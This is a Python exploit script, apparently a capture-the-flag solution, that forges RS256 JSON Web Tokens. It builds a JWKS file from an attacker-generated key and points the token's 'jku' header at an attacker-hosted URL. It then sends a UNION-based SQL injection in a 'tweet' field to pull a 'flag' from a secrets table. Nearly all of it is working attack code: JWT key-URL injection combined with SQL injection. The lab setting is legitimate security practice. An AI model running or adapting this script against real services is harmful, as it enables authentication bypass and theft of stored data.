
# pip install jwcrypto
# pip install requests
# pip install pyjwt
# pip install cryptography
from jwcrypto import jwk
import json
import uuid
import argparse
import sys
import random
import jwt
import requests
import json

arg_parser = argparse.ArgumentParser()
# openssl genrsa -out test.key 4096
# openssl rsa -in test.key -pubout -out test_pub.pem
arg_parser.add_argument('-pub', help='Path to public key.')
arg_parser.add_argument('-priv', help='Path to private key.')
arg_parser.add_argument('-jwks', help='Generate jwks config file.', action='store_true')
arg_parser.add_argument('--kid', help='Set kid', default='pentesting-1337')
arg_parser.add_argument('--jku', help='Set jku', default='http://localhost:9090/jwks.json')
arg_parser.add_argument('--gen-token', help='Generate token.', action='store_true')
arg_parser.add_argument('--get-secret', help='URL to get secret trough SQLi')

cli_args = arg_parser.parse_args()

def create_jwks_file():
    global cli_args
    try:
        with open(cli_args.pub, 'rb') as f:
            data = f.read()
    except FileNotFoundError:
        print(f'File {cli_args.pub} not found.', file=sys.stderr)

    key = jwk.JWK.from_pem(data=data)
    key_id = cli_args.kid
    key.kid = key_id
    public_jwk = json.loads(key.export())
    public_jwk['kid'] = key_id
    public_jwk['use'] = 'sig'
    public_jwk['alg'] = 'RS256'


    jwks_struct = {
        'keys': [public_jwk]
    }

    out_path = 'jwks.json'
    with open(out_path, 'w') as f:
        json.dump(jwks_struct, f, indent=4)


def create_token():
    global cli_args

    payload = {
    'tweeterID': random.randbytes(32).hex(),
    'hasInvitation': True
    }
    token_headers = {
        'kid': cli_args.kid,
        'jku': cli_args.jku
        }
        
    try:
        with open(cli_args.priv, 'rb') as f:
            data = f.read()
    except FileNotFoundError:
        print(f'File {cli_args.priv} not found.', file=sys.stderr)

    token = jwt.encode(payload=payload, key=data, algorithm='RS256', headers=token_headers)
    print(token)
    return token, payload


def get_secret(token: str, user_id: str, use_proxy: bool = False):
    global cli_args
    proxy_setting = {'http': 'http://127.0.0.1:8080'} if use_proxy else None
    payload = json.dumps({'tweet': f"') UNION SELECT '{user_id}', flag FROM secrets --"})
    res = requests.post(cli_args.get_secret, data=payload, headers={'UserUser-Agent': 'Pentest', 'Content-Type': 'application/json'}, cookies={'token': token}, proxies=proxy_setting)
    print(res.text)

token = None

if cli_args.jwks:
    create_jwks_file()
if cli_args.gen_token:
    token, payload = create_token()
if cli_args.get_secret:
    user_id = payload.get('tweeterID')
    get_secret(token, user_id, False)
